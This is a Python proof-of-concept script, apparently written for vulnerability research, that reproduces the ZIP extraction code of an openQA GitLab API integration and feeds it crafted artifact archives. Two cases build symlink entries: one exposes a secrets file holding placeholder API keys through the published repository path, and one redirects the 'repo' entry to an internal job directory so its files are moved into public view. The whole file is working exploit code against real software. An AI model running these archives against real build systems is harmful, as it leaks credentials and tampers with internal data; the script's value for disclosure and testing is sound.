#!/usr/bin/python3
# Harness: replays the exact extraction code of openqa-tests-qubesos api/gitlab_api.py
# (run_test_pr / run_test, lines "with tempfile.NamedTemporaryFile() ... os.rename(...)")
# against attacker-built publish:repo artifact ZIPs. Nothing touches real openQA.
import os, subprocess, zipfile, tempfile, stat, sys, hashlib
W = sys.argv[1]
os.makedirs(W, exist_ok=True)
SECRET = os.path.join(W, "etc_default_gitlab-api")
open(SECRET, "w").write("GITLAB_API_KEY=glpat-FAKE-SECRET\nGITHUB_APP_KEY=FAKE-PRIVATE-KEY\n")
DB = os.path.join(W, "var_lib_openqa_db"); os.makedirs(DB, exist_ok=True)
open(os.path.join(DB, "api-command-deadbeef"), "w").write('{"queued": 1}\n')
open(os.path.join(DB, "qubes_base_jobs.json"), "w").write('{"jobs": [1]}\n')
TARGET_REPO_DIR = os.path.join(W, "factory_repo"); os.makedirs(TARGET_REPO_DIR, exist_ok=True)

def add_symlink(z, name, target):
    zi = zipfile.ZipInfo(name); zi.create_system = 3
    zi.external_attr = (stat.S_IFLNK | 0o777) << 16
    z.writestr(zi, target)

def extract_like_gitlab_api(zip_path, buildid):
    # verbatim logic from gitlab_api.py
    repo_dir = TARGET_REPO_DIR + '/' + buildid
    os.mkdir(repo_dir)
    subprocess.check_output(['unzip', '-q', zip_path, '-d', repo_dir])
    for subdir in os.listdir(repo_dir + '/repo'):
        os.rename(repo_dir + '/repo/' + subdir, repo_dir + '/' + subdir)
    return repo_dir

print("unzip:", subprocess.run(["unzip", "-v"], capture_output=True, text=True).stdout.splitlines()[0])
# Benign control
za = os.path.join(W, "benign.zip")
with zipfile.ZipFile(za, "w") as z:
    z.writestr("repo/key.pub", "PUBKEY\n"); z.writestr("repo/host/repodata/repomd.xml", "<x/>\n")
d = extract_like_gitlab_api(za, "b-control")
print("CONTROL: published entries:", sorted(os.listdir(d)))

# Case A: file symlink inside repo/
zb = os.path.join(W, "caseA.zip")
with zipfile.ZipFile(zb, "w") as z:
    z.writestr("repo/key.pub", "PUBKEY\n"); add_symlink(z, "repo/leak.txt", SECRET)
d = extract_like_gitlab_api(zb, "b-caseA")
p = os.path.join(d, "leak.txt")
print("CASE A: leak.txt is symlink:", os.path.islink(p), "->", os.readlink(p))
print("CASE A: read through published path:", open(p).read().splitlines()[0])

# Case B: top-level 'repo' entry is a symlink to an internal directory
zc = os.path.join(W, "caseB.zip")
with zipfile.ZipFile(zc, "w") as z:
    add_symlink(z, "repo", DB)
before = sorted(os.listdir(DB))
d = extract_like_gitlab_api(zc, "b-caseB")
print("CASE B: internal dir before:", before)
print("CASE B: internal dir after :", sorted(os.listdir(DB)))
print("CASE B: published dir now  :", sorted(e for e in os.listdir(d) if e != "repo"))
print("CASE B: moved file content :", open(os.path.join(d, "api-command-deadbeef")).read().strip())
